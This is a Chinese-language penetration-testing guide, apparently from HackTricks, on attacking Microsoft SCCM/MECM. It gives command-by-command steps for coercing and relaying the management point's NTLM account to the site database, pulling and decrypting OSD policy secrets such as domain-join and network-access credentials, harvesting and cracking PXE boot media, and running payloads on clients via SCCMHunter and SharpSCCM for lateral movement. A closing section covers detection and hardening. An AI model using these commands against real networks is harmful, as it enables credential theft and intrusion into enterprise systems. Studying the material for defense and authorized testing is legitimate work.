# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM 滥用：策略机密与客户端执行

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>简而言之
通过诱使 **System Center Configuration Manager (SCCM) Management Point (MP)** 通过 SMB/RPC 进行身份验证，并将该 NTLM 机器账户**中继**到**站点数据库 (MSSQL)**，即可获得 `smsdbrole_MP` / `smsdbrole_MPUserSvc` 权限。这些角色允许你调用一组存储过程，以获取 **Operating System Deployment (OSD)** 策略数据块（网络访问账户凭据、任务序列变量等）。这些数据块经过十六进制编码/加密，但可使用 **PXEthief** 解码和解密，从而获得明文机密。<sup>[[2]](#references)</sup>

高层攻击链：
1. 发现 MP 和站点数据库 ↦ 未经身份验证的 HTTP 端点 `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`。
2. 启动 `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`。
3. 使用 **PetitPotam**、PrinterBug、DFSCoerce 等诱使 MP 进行身份验证。
4. 通过 SOCKS 代理连接，并以中继得到的 **<DOMAIN>\\<MP-host>$** 账户运行 `mssqlclient.py -windows-auth`。
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   （或 `MP_GetPolicyBodyAfterAuthorization`）
6. 去除 `0xFFFE` BOM，`xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`。

无需接触 PXE 或客户端，即可恢复 `OSDJoinAccount/OSDJoinPassword`、`NetworkAccessUsername/Password` 等机密。<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. 枚举未经身份验证的 MP 端点
MP ISAPI 扩展 **GetAuth.dll** 会公开多个无需身份验证的参数（除非站点仅使用 PKI）：<sup>[[1]](#references)</sup>

| 参数 | 用途 |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | 返回站点签名证书公钥，以及 *x86* / *x64* **所有未知计算机**设备的 GUID。 |
| `MPLIST` | 列出站点中的所有管理点。 |
| `SITESIGNCERT` | 返回主站点签名证书（无需 LDAP 即可识别站点服务器）。 |

获取后续数据库查询中用作 **clientID** 的 GUID：
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. 将 MP 机器账户中继到 MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
触发强制身份验证后，你应该会看到类似内容：
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. 通过存储过程识别 OSD 策略
通过 SOCKS 代理连接（默认端口为 1080）：<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
切换到 **CM_<SiteCode>** 数据库（使用 3 位站点代码，例如 `CM_001`）。

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  查找未知计算机 GUID（可选）
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  列出已分配的策略
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
每行包含 `PolicyAssignmentID`、`Body`（十六进制）、`PolicyID`、`PolicyVersion`。

重点关注以下策略：
* **NAAConfig**  – 网络访问帐户凭据
* **TS_Sequence** – 任务序列变量（OSDJoinAccount/Password）
* **CollectionSettings** – 可能包含运行身份帐户

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  获取完整内容
如果已有 `PolicyID` 和 `PolicyVersion`，可以使用以下方式跳过客户端 ID 要求：
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> 重要：在 SSMS 中增大“检索的最大字符数”（>65535），否则该数据块会被截断。

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. 解码并解密数据块
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
恢复出的机密示例：
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. 相关 SQL 角色和存储过程
中继后，登录名会映射到：<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

这些角色开放了数十项 EXEC 权限，本次攻击中使用的关键权限如下：

| 存储过程 | 用途 |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | 列出应用于 `clientID` 的策略。 |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | 返回完整的策略内容。 |
| `MP_GetListOfMPsInSiteOSD` | 由 `MPKEYINFORMATIONMEDIA` 路径返回。 |

可以通过以下方式查看完整列表：
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXE 启动介质收集（SharpPXE）
* **通过 UDP/4011 接收 PXE 响应**：向配置为支持 PXE 的分发点发送 PXE 启动请求。proxyDHCP 响应会揭示启动路径，例如 `SMSBoot\\x64\\pxe\\variables.dat`（加密配置）和 `SMSBoot\\x64\\pxe\\boot.bcd`，以及可选的加密密钥数据块。<sup>[[4]](#references)</sup>
* **通过 TFTP 获取启动文件**：使用返回的路径通过 TFTP（未经身份验证）下载 `variables.dat`。该文件很小（几 KB），包含加密的媒体变量。
* **解密或破解**：
  - 如果响应中包含解密密钥，将其提供给 **SharpPXE**，即可直接解密 `variables.dat`。
  - 如果没有提供密钥（PXE 媒体受自定义密码保护），SharpPXE 会生成兼容 **Hashcat** 的 `$sccm$aes128$...` 哈希，供离线破解。找回密码后即可解密文件。
* **解析解密后的 XML**：明文变量包含 SCCM 部署元数据（**管理点 URL**、**站点代码**、媒体 GUID 及其他标识符）。SharpPXE 会解析这些内容，并输出一条可直接运行的 **SharpSCCM** 命令，其中预先填入了 GUID/PFX/站点参数，可用于后续滥用。
* **要求**：只需能够通过网络访问 PXE 侦听器（UDP/4011）和 TFTP；无需本地管理员权限。

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. 利用 SCCM 客户端执行实现横向移动

这是**滥用合法部署权限**，而非利用未经身份验证的 SCCM 漏洞：操作人员必须已拥有可部署应用程序或创建/批准客户端脚本的角色（或者控制拥有这些权限的组件/账户）。由此产生的执行可以使用已登录用户的身份，也可以作为 `SYSTEM` 运行，因此被攻陷的 SCCM 控制平面可成为影响重大的横向移动手段。<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>使用 SCCMHunter 部署客户端脚本

通过 [SCCMHunter](https://github.com/garrettfoster13/sccmhunter) 连接到站点服务器后，将目标解析为其 SCCM 资源 ID，进入其上下文，然后提交 PowerShell 脚本。该工具可以创建、批准、执行临时 SCCM 脚本，获取其执行结果并将其移除；禁止脚本作者自行批准脚本的站点需要单独的审批凭据。<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

通常的客户端侧进程祖先链为 `CcmExec.exe -> PowerShell.exe`。如果脚本通过 `$env:USERPROFILE` 写入，而结果出现在 `C:\Windows\System32\config\systemprofile` 下，则所选执行上下文为 `SYSTEM`。<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>使用 SharpSCCM 部署应用程序

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM) 可以为设备创建临时应用程序/部署，并执行命令、本地路径或 UNC 路径。`-s` 用于选择 `SYSTEM` 上下文；如果不指定该选项，`exec` 默认使用已登录用户的身份。所选目标/上下文必须能够访问该路径。<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

应用程序执行的进程祖先链与客户端脚本功能不同。`CcmExec.exe` 接收策略，并使用 `CITaskMgr.dll` 提交异步本地 WMI 请求；承载 SCCM 提供程序、且已经运行的 `WmiPrvSE.exe` 会创建进程。因此，仅监控 `CcmExec.exe -> PowerShell.exe` 的检测器会漏掉应用程序部署执行。<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

该请求包含 `AppDeliveryTypeId`、`Revision`、`ContentPath`、`ActionType`、`UserSid` 和 `SessionId`。`AppProvider.dll` 读取这些输入，解析部署 synclet，并调用 `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`；随后，`ccmcore.dll` 中的 SCCM 封装程序会创建进程。这就解释了为何记录为载荷父进程的是 `WmiPrvSE.exe`，而不是 `CcmExec.exe`。<sup>[[7]](#references)</sup>

> **逆向分析提示：** 在反编译后显示为 `(**(code **)(*services + 0xc8))(services, ...)` 的 64 位 COM 调用中，将字节偏移量除以指针大小：`0xc8 / 8 = 25`。在 `IWbemServices` 中，槽位 25 对应 `ExecMethodAsync`；该方法会立即返回，而 WMI 则将请求转发给提供程序。<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>狩猎应用程序与软件包执行

将**模块加载与进程创建**关联起来，而不要只依赖父进程名称。启用 Sysmon 映像加载遥测后，查找加载了 `C:\Windows\CCM\AppProvider.dll` 的 `WmiPrvSE.exe` 实例，然后将该进程的 `ProcessGuid` 与后续进程创建事件关联，其中事件的 `ParentProcessGuid` 与之匹配。跨终端对照子进程映像和命令行：相比常见的部署启动器，仅在少数客户端上出现的有效载荷更值得优先关注。稀有性只是启发式指标，并非证据——确实存在合法的一次性部署，对手也可能进行大范围部署。<sup>[[7]](#references)</sup>

建立基线时，请考虑以下盲点：<sup>[[7]](#references)</sup>

- x86 应用程序可能会生成 `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application`，而非直接创建应用程序子进程。
- **软件包**部署可能完全跳过 `WmiPrvSE.exe`：`CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`。
- 应用程序部署可能会有意启动 PowerShell，从而产生 `WmiPrvSE.exe -> PowerShell.exe`；PowerShell 脚本块日志记录（事件 ID `4104`）仍有助于还原脚本内容。

在客户端收集 `C:\Windows\CCM\Logs\AppEnforce.log`，以获取应用程序安装/卸载强制执行的详细信息。`execmgr.log` 则记录软件包和任务序列，因此在狩猎应用程序和软件包部署路径时，应同时采集这两种日志。<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. 检测与加固
1. **监控 MP 登录** – 任何 MP 计算机帐户从非其主机 IP 地址登录，都可能意味着中继攻击。<sup>[[1]](#references)</sup>
2. 在站点数据库上启用**身份验证扩展保护 (EPA)**（`PREVENT-14`）。
3. 禁用未使用的 NTLM、强制启用 SMB 签名、限制 RPC（
   与防范 `PetitPotam`/`PrinterBug` 时采用的缓解措施相同）。
4. 使用 IPSec / 双向 TLS 加固 MP ↔ DB 通信。
5. **限制 PXE 暴露面** – 将 UDP/4011 和 TFTP 限制为可信 VLAN，要求提供 PXE 密码，并对 `SMSBoot\\*\\pxe\\variables.dat` 的 TFTP 下载行为发出警报。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>另请参阅
* NTLM 中继基础知识：
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* MSSQL 滥用与后渗透：
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>参考资料
- [1] [我想和你的经理谈谈：通过管理点中继窃取机密](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [错误配置管理器 – ELEVATE-4 和 ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [揭开 SCCM 应用程序执行的面纱](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync 方法](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [日志文件参考 - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
